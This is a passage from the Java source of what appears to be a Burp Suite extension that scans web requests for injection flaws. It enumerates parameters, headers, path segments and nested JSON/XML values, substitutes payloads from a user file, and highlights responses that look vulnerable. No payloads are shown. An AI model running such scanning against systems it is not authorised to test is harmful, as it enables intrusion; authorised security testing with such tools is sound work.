            updated = tryInvokeRequestMethod(req, "withUpdatedUrl", targetUri);
            if (isUrlChanged(req, updated)) return updated;
        } catch (URISyntaxException ignored) {}

        return req;
    }

    private HttpRequest applyRequestPath(HttpRequest req, String newUrl) {
        HttpRequest updated = applyRequestUrl(req, newUrl);
        if (isUrlChanged(req, updated)) return updated;

        updated = tryInvokeRequestMethod(req, "withPath", extractRawPath(newUrl));
        if (isUrlChanged(req, updated)) return updated;

        updated = tryInvokeRequestMethod(req, "withUpdatedPath", extractRawPath(newUrl));
        if (isUrlChanged(req, updated)) return updated;

        return req;
    }

    private boolean isUrlChanged(HttpRequest original, HttpRequest candidate) {
        if (candidate == null || candidate == original) return false;
        try {
            String o = original.url().toString();
            String c = candidate.url().toString();
            return !o.equals(c);
        } catch (Exception ignored) {
            return false;
        }
    }

    private String extractRawPath(String url) {
        try {
            URI uri = URI.create(url);
            return uri.getRawPath();
        } catch (Exception ignored) {
            return "/";
        }
    }

    private String urlEncodeQueryValue(String value) {
        try {
            return URLEncoder.encode(value, StandardCharsets.UTF_8).replace("+", "%20");
        } catch (Exception ignored) {
            return value;
        }
    }

    private String urlEncodePathSegment(String value) {
        try {
            return URLEncoder.encode(value, StandardCharsets.UTF_8).replace("+", "%20");
        } catch (Exception ignored) {
            return value;
        }
    }

    private String urlDecode(String value) {
        try {
            return URLDecoder.decode(value, StandardCharsets.UTF_8);
        } catch (Exception ignored) {
            return value;
        }
    }

    private List<ScanTarget> buildScanTargets(HttpRequest req) {
        List<ScanTarget> targets = new ArrayList<>();
        String hostScope = extractHost(req.url().toString());
        String requestBody = req.bodyToString();
        boolean jsonBody = isJsonBody(req);
        for (ParsedHttpParameter para : req.parameters()) {
            HttpParameterType type = para.type();
            if (jsonBody && (type == HttpParameterType.JSON || type == HttpParameterType.BODY)) {
                continue;
            }
            if (type == HttpParameterType.BODY) {
                List<ScanTarget> embeddedXmlTargets = buildEncodedXmlTargets(requestBody, para.name());
                if (!embeddedXmlTargets.isEmpty()) {
                    targets.addAll(embeddedXmlTargets);
                    continue;
                }
            }
            if (type == HttpParameterType.URL) {
                List<ScanTarget> embeddedJsonTargets = buildEncodedJsonUrlTargets(req, para.name());
                if (!embeddedJsonTargets.isEmpty()) {
                    targets.addAll(embeddedJsonTargets);
                    continue;
                }
            }
            if (type == HttpParameterType.URL || type == HttpParameterType.BODY || type == HttpParameterType.MULTIPART_ATTRIBUTE) {
                targets.add(ScanTarget.parameterTarget(para));
            }
        }

        if (isXmlBody(req)) {
            Matcher matcher = XML_LEAF_PATTERN.matcher(requestBody);
            while (matcher.find()) {
                targets.add(ScanTarget.xmlTarget(matcher.group(1), matcher.group(2).trim()));
            }
        } else if (jsonBody) {
            addJsonTargets(requestBody, targets);
        }

        if (isHeader == 2) {
            for (HttpHeader header : req.headers()) {
                String name = header.name();
                String value = header.value();
                if (isInjectableHeader(name, value)) {
                    String dedupKey = hostScope + "|" + name.trim().toLowerCase();
                    synchronized (scannedHeaderNames) {
                        if (scannedHeaderNames.contains(dedupKey)) {
                            continue;
                        }
                        scannedHeaderNames.add(dedupKey);
                    }
                    targets.add(ScanTarget.headerTarget(name, value));
                }
            }
        }

        if (isPath == 2) {
            targets.addAll(buildPathTargets(req, hostScope));
        }

        return targets;
    }

    private List<ScanTarget> buildEncodedXmlTargets(String requestBody, String paramName) {
        List<ScanTarget> targets = new ArrayList<>();
        String rawValue = findRawFormValue(requestBody, paramName);
        if (rawValue == null || rawValue.isEmpty()) return targets;

        String decoded = rawValue;
        for (int depth = 0; depth <= MAX_URL_DECODE_DEPTH; depth++) {
            if (depth > 0) {
                String next = urlDecode(decoded);
                if (next.equals(decoded)) break;
                decoded = next;
            }
            String trimmed = decoded.trim();
            if (!trimmed.startsWith("<") || !trimmed.endsWith(">")) continue;

            Matcher matcher = XML_LEAF_PATTERN.matcher(decoded);
            while (matcher.find()) {
                String tag = matcher.group(1);
                targets.add(ScanTarget.encodedXmlTarget(paramName + "." + tag, matcher.group(2).trim(),
                        paramName, tag, depth));
            }
            if (!targets.isEmpty()) return targets;
        }
        return targets;
    }

    /**
     * Parses a URL parameter whose decoded value is a JSON object/array, for example
     * id=%7B"uid"%3A1%2C"id"%3A"1"%7D -> id.uid=1, id.id=1. Supports multiple URL-encoding layers.
     */
    private List<ScanTarget> buildEncodedJsonUrlTargets(HttpRequest req, String paramName) {
        List<ScanTarget> result = new ArrayList<>();
        String[] urlParts = splitUrlQuery(req.url().toString());
        if (urlParts == null) return result;
        String rawValue = findRawFormValue(urlParts[1], paramName);
        if (rawValue == null || rawValue.isEmpty()) return result;

        String decoded = rawValue;
        for (int depth = 0; depth <= MAX_URL_DECODE_DEPTH; depth++) {
            if (depth > 0) {
                String next = urlDecode(decoded);
                if (next.equals(decoded)) break;
                decoded = next;
            }
            String trimmed = decoded.trim();
            if (!(trimmed.startsWith("{") || trimmed.startsWith("["))) continue;

            List<ScanTarget> parsed = new ArrayList<>();
            int start = skipJsonWhitespace(decoded, 0);
            if (start >= decoded.length()) continue;
            int end = parseJsonValue(decoded, start, "", parsed, 0);
            if (end < 0 || skipJsonWhitespace(decoded, end) != decoded.length() || parsed.isEmpty()) continue;
            for (ScanTarget leaf : parsed) {
                result.add(ScanTarget.encodedJsonUrlTarget(paramName + "." + leaf.name, leaf.value,
                        leaf.jsonValueStart, leaf.jsonValueEnd, paramName, depth));
            }
            return result;
        }
        return result;
    }

    private String[] splitUrlQuery(String url) {
        if (url == null) return null;
        int hash = url.indexOf('#');
        String fragment = hash >= 0 ? url.substring(hash) : "";
        String withoutFragment = hash >= 0 ? url.substring(0, hash) : url;
        int question = withoutFragment.indexOf('?');
        if (question < 0) return null;
        return new String[]{withoutFragment.substring(0, question), withoutFragment.substring(question + 1), fragment};
    }

    private void addJsonTargets(String body, List<ScanTarget> targets) {
        if (body == null) return;
        int start = skipJsonWhitespace(body, 0);
        if (start >= body.length()) return;

        List<ScanTarget> parsed = new ArrayList<>();
        int end = parseJsonValue(body, start, "", parsed, 0);
        if (end < 0 || skipJsonWhitespace(body, end) != body.length()) return;
        targets.addAll(parsed);
    }

    private int parseJsonValue(String body, int pos, String path, List<ScanTarget> targets, int depth) {
        if (depth > MAX_JSON_DEPTH || pos < 0 || pos >= body.length()) return -1;
        char c = body.charAt(pos);
        if (c == '{') return parseJsonObject(body, pos, path, targets, depth);
        if (c == '[') return parseJsonArray(body, pos, path, targets, depth);
        if (c == '"') {
            int end = findJsonStringEnd(body, pos);
            if (end < 0) return -1;
            String decoded = decodeJsonString(body, pos + 1, end - 1);
            targets.add(ScanTarget.jsonPathTarget(path.isEmpty() ? "$" : path, decoded, pos, end));
            return end;
        }

        int end = findJsonLiteralEnd(body, pos);
        if (end < 0) return -1;
        String raw = body.substring(pos, end);
        if ("true".equals(raw) || "false".equals(raw) || "null".equals(raw)
                || JSON_NUMBER_PATTERN.matcher(raw).matches()) {
            targets.add(ScanTarget.jsonPathTarget(path.isEmpty() ? "$" : path, raw, pos, end));
            return end;
        }
        return -1;
    }

    private int parseJsonObject(String body, int start, String path, List<ScanTarget> targets, int depth) {
        if (depth > MAX_JSON_DEPTH) return -1;
        int len = body.length();
        int pos = skipJsonWhitespace(body, start + 1);
        if (pos >= len) return -1;
        if (body.charAt(pos) == '}') {
            addEmptyJsonTarget(path, start, pos + 1, targets);
            return pos + 1;
        }

        while (pos < len) {
            if (body.charAt(pos) != '"') return -1;
            int keyEnd = findJsonStringEnd(body, pos);
            if (keyEnd < 0) return -1;
            String key = decodeJsonString(body, pos + 1, keyEnd - 1);

            pos = skipJsonWhitespace(body, keyEnd);
            if (pos >= len || body.charAt(pos) != ':') return -1;
            pos = skipJsonWhitespace(body, pos + 1);
            if (pos >= len) return -1;

            String childPath = path.isEmpty() ? key : path + "." + key;
            int valueEnd = parseJsonValue(body, pos, childPath, targets, depth + 1);
            if (valueEnd < 0) return -1;

            pos = skipJsonWhitespace(body, valueEnd);
            if (pos >= len) return -1;
            char separator = body.charAt(pos);
            if (separator == ',') {
                pos = skipJsonWhitespace(body, pos + 1);
            } else if (separator == '}') {
                return pos + 1;
            } else {
                return -1;
            }
        }
        return -1;
    }

    private int parseJsonArray(String body, int start, String path, List<ScanTarget> targets, int depth) {
        if (depth > MAX_JSON_DEPTH) return -1;
        int len = body.length();
        int pos = skipJsonWhitespace(body, start + 1);
        if (pos >= len) return -1;
        if (body.charAt(pos) == ']') {
            addEmptyJsonTarget(path, start, pos + 1, targets);
            return pos + 1;
        }

        int index = 0;
        while (pos < len) {
            String childPath = path.isEmpty() ? "[" + index + "]" : path + "[" + index + "]";
            int valueEnd = parseJsonValue(body, pos, childPath, targets, depth + 1);
            if (valueEnd < 0) return -1;

            pos = skipJsonWhitespace(body, valueEnd);
            if (pos >= len) return -1;
            char separator = body.charAt(pos);
            if (separator == ',') {
                pos = skipJsonWhitespace(body, pos + 1);
                index++;
            } else if (separator == ']') {
                return pos + 1;
            } else {
                return -1;
            }
        }
        return -1;
    }

    private void addEmptyJsonTarget(String path, int start, int end, List<ScanTarget> targets) {
        targets.add(ScanTarget.jsonPathTarget(path.isEmpty() ? "$" : path, "", start, end));
    }

    private int findJsonStringEnd(String body, int quotePos) {
        int i = quotePos + 1;
        while (i < body.length()) {
            char c = body.charAt(i);
            if (c == '\\') {
                i += 2;
                continue;
            }
            if (c == '"') return i + 1;
            i++;
        }
        return -1;
    }

    private int findJsonLiteralEnd(String body, int pos) {
        int i = pos;
        while (i < body.length()) {
            char c = body.charAt(i);
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n' || c == ',' || c == '}' || c == ']') break;
            i++;
        }
        return i > pos ? i : -1;
    }

    private int skipJsonWhitespace(String body, int pos) {
        int len = body.length();
        while (pos < len) {
            char c = body.charAt(pos);
            if (c != ' ' && c != '\t' && c != '\r' && c != '\n') break;
            pos++;
        }
        return pos;
    }

    private String decodeJsonString(String body, int from, int to) {
        StringBuilder sb = new StringBuilder(Math.max(0, to - from));
        int i = from;
        while (i < to) {
            char c = body.charAt(i++);
            if (c != '\\') {
                sb.append(c);
                continue;
            }
            if (i >= to) {
                sb.append('\\');
                break;
            }
            char escaped = body.charAt(i++);
            switch (escaped) {
                case '"': sb.append('"'); break;
                case '\\': sb.append('\\'); break;
                case '/': sb.append('/'); break;
                case 'b': sb.append('\b'); break;
                case 'f': sb.append('\f'); break;
                case 'n': sb.append('\n'); break;
                case 'r': sb.append('\r'); break;
                case 't': sb.append('\t'); break;
                case 'u':
                    if (i + 4 <= to) {
                        int value = 0;
                        boolean valid = true;
                        for (int j = 0; j < 4; j++) {
                            int digit = hexDigit(body.charAt(i + j));
                            if (digit < 0) {
                                valid = false;
                                break;
                            }
                            value = (value << 4) | digit;
                        }
                        if (valid) {
                            sb.append((char) value);
                            i += 4;
                        } else {
                            sb.append('u');
                        }
                    } else {
                        sb.append('u');
                    }
                    break;
                default:
                    sb.append(escaped);
                    break;
            }
        }
        return sb.toString();
    }

    private int hexDigit(char c) {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return -1;
    }

    private List<ScanTarget> buildPathTargets(HttpRequest req, String hostScope) {
        List<ScanTarget> targets = new ArrayList<>();
        try {
            URI uri = URI.create(req.url().toString());
            String rawPath = uri.getRawPath();
            if (rawPath == null || rawPath.isEmpty()) return targets;

            String[] parts = rawPath.split("/", -1);
            int pathIndex = 0;
            for (String part : parts) {
                if (part == null || part.isEmpty()) continue;
                String trimmed = part.trim();
                if (trimmed.isEmpty()) continue;
                if (trimmed.contains(".")) {
                    pathIndex++;
                    continue;
                }
                String dedupKey = hostScope + "|" + urlDecode(trimmed).trim().toLowerCase();
                synchronized (scannedPathValues) {
                    if (scannedPathValues.contains(dedupKey)) {
                        pathIndex++;
                        continue;
                    }
                    scannedPathValues.add(dedupKey);
                }
                targets.add(ScanTarget.pathTarget("path[" + pathIndex + "]", trimmed, pathIndex));
                pathIndex++;
            }
        } catch (Exception ignored) {}
        return targets;
    }

    private boolean isInjectableHeader(String name, String value) {
        if (name == null || value == null) return false;
        String n = name.trim().toLowerCase();
        if (n.isEmpty()) return false;
        if (HEADER_BLACKLIST.contains(n) || customHeaderBlacklist.contains(n)) {
            return false;
        }
        return !value.trim().isEmpty();
    }

    private Set<String> parseHeaderBlacklist(String text) {
        Set<String> set = new HashSet<>();
        if (text == null || text.trim().isEmpty()) return set;
        for (String item : text.split(",")) {
            String v = item == null ? "" : item.trim().toLowerCase();
            if (!v.isEmpty()) set.add(v);
        }
        return set;
    }

    private String loadDiyPayloadText() {
        Path path = Paths.get(DIY_PAYLOAD_FILE);
        if (!Files.exists(path)) {
            saveDiyPayloadText(DEFAULT_DIY_PAYLOAD);
            return DEFAULT_DIY_PAYLOAD;
        }

        StringBuilder sb = new StringBuilder();
        try (BufferedReader in = Files.newBufferedReader(path, StandardCharsets.UTF_8)) {
            String line;
            while ((line = in.readLine()) != null) {
                sb.append(line).append("\n");
            }
        } catch (IOException e) {
            appendLog("读取payload文件失败，使用默认payload: " + e.getMessage());
            return DEFAULT_DIY_PAYLOAD;
        }

        String text = sb.toString().trim();
        return text.isEmpty() ? DEFAULT_DIY_PAYLOAD : text;
    }

    private boolean saveDiyPayloadText(String content) {
        Path path = Paths.get(DIY_PAYLOAD_FILE);
        try (BufferedWriter out = Files.newBufferedWriter(path, StandardCharsets.UTF_8)) {
            out.write(content == null ? "" : content);
            return true;
        } catch (IOException e) {
            appendLog("写入payload文件失败: " + e.getMessage());
            return false;
        }
    }

    private static final class ScanTarget {
        final boolean isHeaderTarget;
        final boolean isPathTarget;
        final boolean isXmlTarget;
        final boolean isJsonPathTarget;
        final boolean isEncodedXmlTarget;
        final boolean isEncodedJsonTarget;
        final String name;
        final String value;
        final HttpParameterType paramType;
        final int pathIndex;
        final int jsonValueStart;
        final int jsonValueEnd;
        final String wrapperParam;
        final String nestedTag;
        final int wrapperEncodeDepth;

        private ScanTarget(boolean isHeaderTarget, boolean isPathTarget, boolean isXmlTarget, boolean isJsonPathTarget,
                           String name, String value, HttpParameterType paramType, int pathIndex,
                           int jsonValueStart, int jsonValueEnd) {
            this(isHeaderTarget, isPathTarget, isXmlTarget, isJsonPathTarget, name, value, paramType, pathIndex,
                    jsonValueStart, jsonValueEnd, false, false, null, null, 0);
        }

        private ScanTarget(boolean isHeaderTarget, boolean isPathTarget, boolean isXmlTarget, boolean isJsonPathTarget,
                           String name, String value, HttpParameterType paramType, int pathIndex,
                           int jsonValueStart, int jsonValueEnd, boolean isEncodedXmlTarget, boolean isEncodedJsonTarget,
                           String wrapperParam, String nestedTag, int wrapperEncodeDepth) {
            this.isHeaderTarget = isHeaderTarget;
            this.isPathTarget = isPathTarget;
            this.isXmlTarget = isXmlTarget;
            this.isJsonPathTarget = isJsonPathTarget;
            this.isEncodedXmlTarget = isEncodedXmlTarget;
            this.isEncodedJsonTarget = isEncodedJsonTarget;
            this.name = name;
            this.value = value;
            this.paramType = paramType;
            this.pathIndex = pathIndex;
            this.jsonValueStart = jsonValueStart;
            this.jsonValueEnd = jsonValueEnd;
            this.wrapperParam = wrapperParam;
            this.nestedTag = nestedTag;
            this.wrapperEncodeDepth = wrapperEncodeDepth;
        }

        static ScanTarget parameterTarget(ParsedHttpParameter para) {
            return new ScanTarget(false, false, false, false, para.name(), para.value(), para.type(),
                    -1, -1, -1);
        }

        static ScanTarget headerTarget(String name, String value) {
            return new ScanTarget(true, false, false, false, name, value, null, -1, -1, -1);
        }

        static ScanTarget pathTarget(String name, String value, int pathIndex) {
            return new ScanTarget(false, true, false, false, name, value, null, pathIndex, -1, -1);
        }

        static ScanTarget xmlTarget(String name, String value) {
            return new ScanTarget(false, false, true, false, name, value, null, -1, -1, -1);
        }

        static ScanTarget jsonPathTarget(String name, String value, int valueStart, int valueEnd) {
            return new ScanTarget(false, false, false, true, name, value, null, -1, valueStart, valueEnd);
        }

        static ScanTarget encodedXmlTarget(String name, String value, String wrapperParam, String nestedTag,
                                           int wrapperEncodeDepth) {
            return new ScanTarget(false, false, false, false, name, value, null, -1, -1, -1,
                    true, false, wrapperParam, nestedTag, wrapperEncodeDepth);
        }

        static ScanTarget encodedJsonUrlTarget(String name, String value, int valueStart, int valueEnd,
                                               String wrapperParam, int wrapperEncodeDepth) {
            return new ScanTarget(false, false, false, false, name, value, null, -1, valueStart, valueEnd,
                    false, true, wrapperParam, null, wrapperEncodeDepth);
        }
    }

    private HttpRequest buildJsonPathRequest(HttpRequest req, int valueStart, int valueEnd, String newValue) {
        String body = req.bodyToString();
        if (valueStart < 0 || valueEnd < valueStart || valueEnd > body.length()) return req;
        String literal = "\"" + escapeJson(newValue) + "\"";
        return withUpdatedBodySafely(req, body.substring(0, valueStart) + literal + body.substring(valueEnd));
    }

    private String findRawFormValue(String body, String paramName) {
        if (body == null || paramName == null) return null;
        for (String pair : body.split("&", -1)) {
            int eq = pair.indexOf('=');
            String rawName = eq >= 0 ? pair.substring(0, eq) : pair;
            if (!paramName.equals(urlDecode(rawName))) continue;
            return eq >= 0 ? pair.substring(eq + 1) : "";
        }
        return null;
    }

    private String replaceRawFormValue(String body, String paramName, String newRawValue) {
        if (body == null || paramName == null) return body;
        String[] pairs = body.split("&", -1);
        boolean replaced = false;
        for (int i = 0; i < pairs.length; i++) {
            String pair = pairs[i];
            int eq = pair.indexOf('=');
            String rawName = eq >= 0 ? pair.substring(0, eq) : pair;
            if (!paramName.equals(urlDecode(rawName))) continue;
            pairs[i] = (eq >= 0 ? pair.substring(0, eq + 1) : rawName + "=") + newRawValue;
            replaced = true;
            break;
        }
        return replaced ? String.join("&", pairs) : body;
    }

    private String buildXmlText(String xml, String fieldName, String newValue) {
        if (xml == null || fieldName == null) return null;
        String tag = Pattern.quote(fieldName);
        Pattern element = Pattern.compile("(<\\s*" + tag + "\\s*>)([\\s\\S]*?)(<\\s*/\\s*" + tag + "\\s*>)", Pattern.CASE_INSENSITIVE);
        Matcher matcher = element.matcher(xml);
        if (matcher.find()) {
            String replacement = matcher.group(1)
                    + Matcher.quoteReplacement(escapeXml(newValue))
                    + matcher.group(3);
            return matcher.replaceFirst(Matcher.quoteReplacement(replacement));
        }
        return null;
    }

    private HttpRequest buildXmlRequest(HttpRequest req, String fieldName, String newValue) {
        String updated = buildXmlText(req.bodyToString(), fieldName, newValue);
        return updated == null ? req : withUpdatedBodySafely(req, updated);
    }

    private HttpRequest buildEncodedXmlRequest(HttpRequest req, ScanTarget target, String newValue) {
        String body = req.bodyToString();
        String rawValue = findRawFormValue(body, target.wrapperParam);
        if (rawValue == null) return req;

        String decoded = rawValue;
        for (int i = 0; i < target.wrapperEncodeDepth; i++) {
            String next = urlDecode(decoded);
            if (next.equals(decoded)) return req;
            decoded = next;
        }

        String mutated = buildXmlText(decoded, target.nestedTag, newValue);
        if (mutated == null) return req;

        String encoded = mutated;
        for (int i = 0; i < target.wrapperEncodeDepth; i++) {
            encoded = urlEncodeQueryValue(encoded);
        }
        String updated = replaceRawFormValue(body, target.wrapperParam, encoded);
        return updated.equals(body) ? req : withUpdatedBodySafely(req, updated);
    }

    private boolean isJsonBody(HttpRequest req) {
        String ct = req.headerValue("Content-Type");
        if (ct != null && ct.toLowerCase().contains("application/json")) return true;
        String body = req.bodyToString().trim();
        return body.startsWith("{") || body.startsWith("[");
    }

    private boolean isXmlBody(HttpRequest req) {
        String ct = req.headerValue("Content-Type");
        if (ct != null) {
            String lower = ct.toLowerCase();
            if (lower.contains("application/xml") || lower.contains("text/xml")) return true;
        }
        return req.bodyToString().trim().startsWith("<");
    }

    private boolean isChunkedTransfer(HttpRequest req) {
        String te = req.headerValue("Transfer-Encoding");
        return te != null && te.toLowerCase().contains("chunked");
    }

    private HttpRequest normalizeBodyFraming(HttpRequest req) {
        HttpRequest normalized = req.withBody(req.bodyToString());
        normalized = tryInvokeRequestMethod(normalized, "withRemovedHeader", "Transfer-Encoding");
        normalized = tryInvokeRequestMethod(normalized, "withRemovedHeader", "transfer-encoding");

        int contentLength = normalized.bodyToString().getBytes(StandardCharsets.UTF_8).length;
        String lenValue = String.valueOf(contentLength);

        HttpRequest updated = tryInvokeRequestMethod(normalized, "withUpdatedHeader", "Content-Length", lenValue);
        if (updated == normalized) {
            updated = tryInvokeRequestMethod(normalized, "withAddedHeader", "Content-Length", lenValue);
        }
        return updated;
    }

    private HttpRequest tryInvokeRequestMethod(HttpRequest req, String methodName, String arg1) {
        try {
            Method m = req.getClass().getMethod(methodName, String.class);
            Object ret = m.invoke(req, arg1);
            if (ret instanceof HttpRequest) return (HttpRequest) ret;
        } catch (Exception ignored) {}
        return req;
    }

    private HttpRequest tryInvokeRequestMethod(HttpRequest req, String methodName, String arg1, String arg2) {
        try {
            Method m = req.getClass().getMethod(methodName, String.class, String.class);
            Object ret = m.invoke(req, arg1, arg2);
            if (ret instanceof HttpRequest) return (HttpRequest) ret;
        } catch (Exception ignored) {}
        return req;
    }

    private HttpRequest tryInvokeRequestMethod(HttpRequest req, String methodName, URI arg1) {
        try {
            Method m = req.getClass().getMethod(methodName, URI.class);
            Object ret = m.invoke(req, arg1);
            if (ret instanceof HttpRequest) return (HttpRequest) ret;
        } catch (Exception ignored) {}
        return req;
    }

    private String escapeJson(String value) {
        if (value == null) return "";
        StringBuilder sb = new StringBuilder(value.length() + 16);
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            switch (c) {
                case '\\': sb.append("\\\\"); break;
                case '"': sb.append("\\\""); break;
                case '\b': sb.append("\\b"); break;
                case '\f': sb.append("\\f"); break;
                case '\n': sb.append("\\n"); break;
                case '\r': sb.append("\\r"); break;
                case '\t': sb.append("\\t"); break;
                default:
                    if (c < 0x20) {
                        sb.append(String.format("\\u%04x", (int) c));
                    } else {
                        sb.append(c);
                    }
                    break;
            }
        }
        return sb.toString();
    }

    private String escapeXml(String value) {
        return value
                .replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace("\"", "&quot;")
                .replace("'", "&apos;");
    }

    // =========================================================
    // MD5
    // =========================================================
    private String md5(String key) {
        char[] hex = {'0','1','2','3','4','5','6','7','8','9','A','B','C','D','E','F'};
        try {
            MessageDigest md     = MessageDigest.getInstance("MD5");
            byte[]        digest = md.digest(key.getBytes(StandardCharsets.UTF_8));
            StringBuilder sb     = new StringBuilder();
            for (byte b : digest) {
                sb.append(hex[(b >>> 4) & 0xF]).append(hex[b & 0xF]);
            }
            return sb.toString();
        } catch (Exception e) { return ""; }
    }

    // =========================================================
    // 主表模型方法
    // =========================================================
    public int getRowCount() {
        synchronized (log) {
            return log.size();
        }
    }
    public int    getColumnCount() { return 5; }

    public String getColumnName(int column) {
        switch (column) {
            case 0: return "#";
            case 1: return "来源";
            case 2: return "URL";
            case 3: return "长度";
            case 4: return "状态";
            default: return "";
        }
    }

    public Object getValueAt(int row, int column) {
        LogEntry e;
        synchronized (log) {
            if (row < 0 || row >= log.size()) return "";
            e = log.get(row);
        }
        switch (column) {
            case 0: return e.id;
            case 1: return e.toolFlag == 1024 ? "手动发送" : ("Tool:" + e.toolFlag);
            case 2: return e.url;
            case 3: return e.message.response() != null ? e.message.response().body().length() : 0;
            case 4: return e.state;
            default: return "";
        }
    }

    public boolean isVulnRow(int row) {
        synchronized (log) {
            return row >= 0 && row < log.size() && log.get(row).isVulnRow;
        }
    }

    public void fireTableRowsInserted(int first, int last) {
        ((AbstractTableModel) logTable.getModel()).fireTableRowsInserted(first, last);
    }

    public void fireTableDataChanged() {
        ((AbstractTableModel) logTable.getModel()).fireTableDataChanged();
    }

    // =========================================================
    // 内部类
    // =========================================================
    static class RequestMd5 {
        public final String md5Data;
        public RequestMd5(String d) { md5Data = d; }
    }

    static class LogEntry {
        public final int    id;
        public final int    toolFlag;
        public final HttpRequestResponse message;
        public final String url;
        public final String parameter;
        public       String value;
        public       String change;
        public final String dataMd5;
        public final int    times;
        public final int    code;
        public       String state;
        public       boolean isVulnRow; // true = 标黄

        public LogEntry(int id, int toolFlag, HttpRequestResponse message, String url,
                        String parameter, String value, String change, String dataMd5,
                        int times, String state, int code, boolean isVulnRow) {
            this.id         = id;
            this.toolFlag   = toolFlag;
            this.message    = message;
            this.url        = url;
            this.parameter  = parameter;
            this.value      = value;
            this.change     = change;
            this.dataMd5    = dataMd5;
            this.times      = times;
            this.state      = state;
            this.code       = code;
            this.isVulnRow  = isVulnRow;
        }
    }

    // ── 详情表模型 ────────────────────────────────────────────
    class MyModel extends AbstractTableModel {
        @Override
        public int getRowCount() {
            synchronized (log3) {
                return log3.size();
            }
        }
        @Override public int getColumnCount() { return 6; }

        @Override
        public String getColumnName(int col) {
            switch (col) {
                case 0: return "参数";
                case 1: return "payload";
                case 2: return "长度";
                case 3: return "变化";
                case 4: return "用时";
                case 5: return "状态码";
                default: return "";
            }
        }

        @Override
        public Object getValueAt(int row, int col) {
            LogEntry e;
            synchronized (log3) {
                if (row < 0 || row >= log3.size()) return "";
                e = log3.get(row);
            }
            switch (col) {
                case 0: return e.parameter;
                case 1: return e.value;
                case 2: return e.message.response() != null ? e.message.response().body().length() : 0;
                case 3: return e.change;
                case 4: return e.times;
                case 5: return e.code;
                default: return "";
            }
        }
    }

    // ── 主列表（带黄色高亮渲染器）────────────────────────────
    class Table extends JTable {
        public Table(BurpExtender m) {
            super(new AbstractTableModel() {
                @Override public int    getRowCount()            { return m.getRowCount(); }
                @Override public int    getColumnCount()         { return m.getColumnCount(); }
                @Override public String getColumnName(int c)     { return m.getColumnName(c); }
                @Override public Object getValueAt(int r, int c) { return m.getValueAt(r, c); }
            });

            // 黄色高亮：存在注入的行整行标黄
            DefaultTableCellRenderer renderer = new DefaultTableCellRenderer() {
                @Override
                public Component getTableCellRendererComponent(
                        JTable table, Object value, boolean isSelected,
                        boolean hasFocus, int row, int column) {
                    Component c = super.getTableCellRendererComponent(
                            table, value, isSelected, hasFocus, row, column);
                    if (!isSelected) {
                        c.setBackground(m.isVulnRow(row)
                                ? new Color(255, 255, 0)   // 注入行 → 黄色
                                : Color.WHITE);
                    }
                    return c;
                }
            };
            // 对所有列应用该渲染器
            for (int i = 0; i < getColumnCount(); i++) {
                getColumnModel().getColumn(i).setCellRenderer(renderer);
            }
        }

        @Override
        public void changeSelection(int row, int col, boolean toggle, boolean extend) {
            LogEntry entry;
            synchronized (log) {
                if (row < 0 || row >= log.size()) return;
                entry = log.get(row);
            }
            dataMd5Id = entry.dataMd5;

            synchronized (log3) {
                log3.clear();
                synchronized (log2) {
                    for (LogEntry le : log2) {
                        if (le.dataMd5.equals(dataMd5Id)) log3.add(le);
                    }
                }
            }
            model.fireTableDataChanged();

            requestViewer.setRequest(entry.message.request());
            responseViewer.setResponse(entry.message.response());
            super.changeSelection(row, col, toggle, extend);
        }
    }

    // ── 详情列表（prepareRenderer 覆写，黄色高亮，列数无关）──────────────
    class TableLog2 extends JTable {
        public TableLog2(TableModel m) { super(m); }

        @Override
        public Component prepareRenderer(javax.swing.table.TableCellRenderer renderer, int row, int column) {
            Component c = super.prepareRenderer(renderer, row, column);
            if (!isRowSelected(row)) {
                boolean vulnRow = false;
                synchronized (log3) {
                    if (row >= 0 && row < log3.size()) {
                        vulnRow = log3.get(row).isVulnRow;
                    }
                }
                c.setBackground(vulnRow ? new Color(255, 255, 0) : Color.WHITE);
            }
            return c;
        }

        @Override
        public void changeSelection(int row, int col, boolean toggle, boolean extend) {
            LogEntry e = null;
            synchronized (log3) {
                if (row >= 0 && row < log3.size()) {
                    e = log3.get(row);
                }
            }
            if (e != null) {
                requestViewer.setRequest(e.message.request());
                responseViewer.setResponse(e.message.response());
            }
            super.changeSelection(row, col, toggle, extend);
        }
    }
}
